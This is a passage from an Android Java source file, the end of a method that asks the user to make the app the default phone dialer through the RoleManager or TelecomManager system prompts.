                            Intent intent = rm.createRequestRoleIntent(RoleManager.ROLE_DIALER);
                            activity.startActivityForResult(intent, REQ_DEFAULT_DIALER);
                            return;
                        }
                    }
                    if (Build.VERSION.SDK_INT >= 23) {
                        Intent intent = new Intent(TelecomManager.ACTION_CHANGE_DEFAULT_DIALER);
                        intent.putExtra(TelecomManager.EXTRA_CHANGE_DEFAULT_DIALER_PACKAGE_NAME, activity.getPackageName());
                        activity.startActivityForResult(intent, REQ_DEFAULT_DIALER);
                    }
                } catch (Throwable ignored) {
                }
            }
        });
    }
}
